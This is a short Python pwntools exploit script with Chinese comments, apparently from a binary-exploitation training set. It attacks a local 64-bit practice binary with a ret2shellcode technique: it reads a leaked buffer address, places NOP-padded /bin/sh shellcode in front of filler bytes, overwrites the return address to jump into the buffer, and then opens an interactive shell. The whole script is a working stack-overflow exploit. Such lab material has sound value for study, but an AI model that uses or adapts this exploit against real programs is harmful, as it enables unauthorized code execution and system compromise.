#!/usr/bin/env python3
"""ret2shellcode（64 位 mprotect 版）：把 shellcode 写进 RWX 的 buf2 并跳过去执行。"""
from pwn import context, process, asm, shellcraft, flat, p64

from common import OFFSET_64, load, checksec_hint

context.arch = "amd64"
context.log_level = "info"

elf, path = load("ret2shellcode_new")
print("[*] checksec:\n" + checksec_hint(elf))

io = process(path)
io.recvuntil(b"buf2 address: ")
buf2 = int(io.recvline().strip(), 16)
print(f"[*] buf2 @ {buf2:#x}")

shellcode = asm(shellcraft.sh())
print(f"[*] shellcode length = {len(shellcode)}")

# 前 100 字节会被 strncpy 复制到 buf2；120 字节处是返回地址
payload = shellcode.ljust(100, b"\x90")
payload = payload.ljust(OFFSET_64, b"A")
payload += p64(buf2)

# 注意：上面的 recvuntil 已经把 "No system for you this time !!!" 一起读掉了，
# 所以这里不能用 sendlineafter 再等它，否则会永久阻塞。直接发送 payload。
io.sendline(payload)
io.sendline(b"id")
print("[*] shell 测试输出:", io.recvline(timeout=2))
io.interactive()
